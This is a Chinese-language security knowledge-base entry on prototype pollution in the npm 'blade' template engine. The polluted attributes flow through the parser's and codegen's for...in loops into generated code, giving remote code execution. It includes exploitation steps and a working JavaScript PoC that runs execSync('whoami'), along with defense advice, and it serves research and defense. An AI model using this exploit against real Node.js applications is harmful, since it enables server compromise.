---
id: web-nodejs-prototype-pollution-blade-attribute-ast-injection-rce
title: blade 模板引擎 AST Injection：parse_attributes 的 for...in 枚举原型属性，污染 name/value/code 后 codegen 把 code 拼进生成代码 RCE
type: scenario
domain: web
path: web/nodejs/prototype-pollution
technique: blade-parser-attributes-for-in-ast-injection-rce
aliases:
- blade AST Injection
- parse_attributes 原型污染
- attrs for in 继承属性
- blade 模板 RCE
- attrs[i].code 拼接
tags:
- web
- nodejs
- prototype-pollution
- ast-injection
- blade
- template-engine
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-13'
updated: '2026-11-13'
verification:
  verified_by: verifier-V708
  verified_at: '2026-11-13T23:06:38+08:00'
  notes: 已对照原文、parser/compiler 源码截图核对；npm blade@2.6.5 实测 otherprop 复现 undefined 读 text 报错、name/value/code 污染对象触发注入代码执行（RCE 成立，codegen for...in 直接枚举 attrs 继承属性）；版本为实测版本，原文未标受影响区间故不设 affected_versions
---

## 一句话结论

npm 包 `blade` 的模板解析器在聚合 HTML 属性时使用 `for (var i in next_attrs) { attrs[next_attrs[i].name] = next_attrs[i].value }`，`for...in` 会枚举 `Object.prototype` 上的可枚举属性；攻击者通过原型链污染写入 `Object.prototype.someprop = {name, value, code}` 后，该属性会被当成一个“属性”塞进 AST 的 attributes，随后 codegen 中 `for (var i in attrs)` 再次枚举它并把 `attrs[i].code` 直接字符串拼接进生成代码（`varAttrs += ... + attrs[i].code + ...`），模板函数编译执行时 `code` 作为 JS 表达式求值，形成 AST Injection → RCE。

## 原理

- **解析器属性聚合的缺陷**：blade 的 parser 在 `parse_attributes` 返回后用闭包构造 attributes 对象：
  `var attrs = {}; attrs[first_attr.name] = first_attr.value; for (var i in next_attrs) attrs[next_attrs[i].name] = next_attrs[i].value;`
  由于 `next_attrs` 是普通对象/数组，`for...in` 会遍历原型链上的可枚举属性；原型被污染时，`next_attrs[i]` 就是攻击者注入的 `{name, value, code}`。
- **codegen 二次枚举并直接拼接**：编译器遍历 `for (var i in attrs)`，当属性没有 `text` 时进入 code 分支：
  `varAttrs += "," + JSON.stringify(i) + ":{v:" + attrs[i].code + (attrs[i].escape ? ",e:1":"") + ...`
  `attrs[i].code` 未经转义/校验，被原样拼进模板生成函数的源码（最终 `new Function` 执行），因此 `code` 里写任意 JS 表达式即可执行。
- **为什么需要 name/value**：注入对象必须同时带 `name`（作为 attrs 的键）与 `value`，否则解析/生成阶段会因 `undefined` 报错（如 `attrs[i].text` 读取 undefined 的 `text`）；补上三件套后即稳定进入 code 分支。
- **利用前提**：应用使用 `blade.compile()` 且存在原型链污染入口；与 pug/jade 的 AST Injection 同类，都是“解析器/codegen 用 `for...in` 或未做 own-property 校验读取 AST 属性”。

## 触发条件

- Node.js 应用依赖 `blade` 模板引擎并在服务端编译模板。
- 存在任意原型链污染（JSON merge/unflatten/深拷贝等可写 `__proto__`）。
- 污染发生在模板编译之前；模板内容可固定。

## 利用步骤

1. 确认 blade 版本与编译调用（`blade.compile(template, options, cb)`）。
2. 通过污染入口写入：
   `Object.prototype.someprop = {name:'somename', value:'somevalue', code:"process.mainModule.require('child_process').execSync('whoami')"}`。
3. 触发任意模板编译；解析阶段 `parse_attributes` 的 `for...in` 把 `someprop` 当作属性加入 AST。
4. codegen 的 `for...in` 读取 `attrs['somename'].code` 并拼接进生成函数；编译/渲染时执行命令。
5. 调试线索：若污染对象缺 `name`/`value`，报错 `TypeError: Compile error: Cannot read properties of undefined (reading 'text')`，AST 中出现 `undefined` 属性；补齐字段即可。

## PoC

```javascript
const blade = require('blade');

// 原型链污染（任意入口均可：merge、unflatten、JSON 深拷贝…）
Object.prototype.someprop = {
  name: 'somename',
  value: 'somevalue',
  code: "process.mainModule.require('child_process').execSync('whoami')"
};

const template = 'html\n  body\n    h1 Blade is cool';
blade.compile(template, {}, function (err, tmpl) {
  console.log(err);   // 编译/渲染时执行 code
});
```

## 变体与关联

- 与 `web-nodejs-prototype-pollution-pug-block-line-ast-injection-rce`（pug `block`+`line`）、`web-nodejs-prototype-pollution-jade-line-debugitem-rce`（jade `self`+`line`）同属“原型污染 → 模板 AST/代码生成注入”；本篇入口是 blade parser 的 attributes `for...in`，落到 codegen 的 `attrs[i].code` 拼接。
- 与 `web-nodejs-ssti-handlebars-ast-injection` 对比：Handlebars 是攻击者直接传入 AST 对象，本篇是原型污染间接触发，入口不同。
- 同类审计点：任何解析器/codegen 中未做 `Object.prototype.hasOwnProperty.call(obj, key)` 的 `for...in` 或 `obj.prop` 继承读取，都应结合原型污染评估。

## 检测与防御

- 消除原型链污染入口：禁止 `__proto__`/`constructor.prototype` 键，使用 `Object.create(null)`、`Object.freeze(Object.prototype)` 或安全 merge 库。
- 模板引擎侧：`for...in` 改为 `Object.keys()`/`hasOwnProperty` 校验；对 codegen 拼接的 `code` 做类型/语法白名单，不把属性值当 JS 源码拼接。
- 升级/替换无维护的 `blade` 包；代码审计重点关注 parser/codegen 的 `for...in` 与属性继承读取。
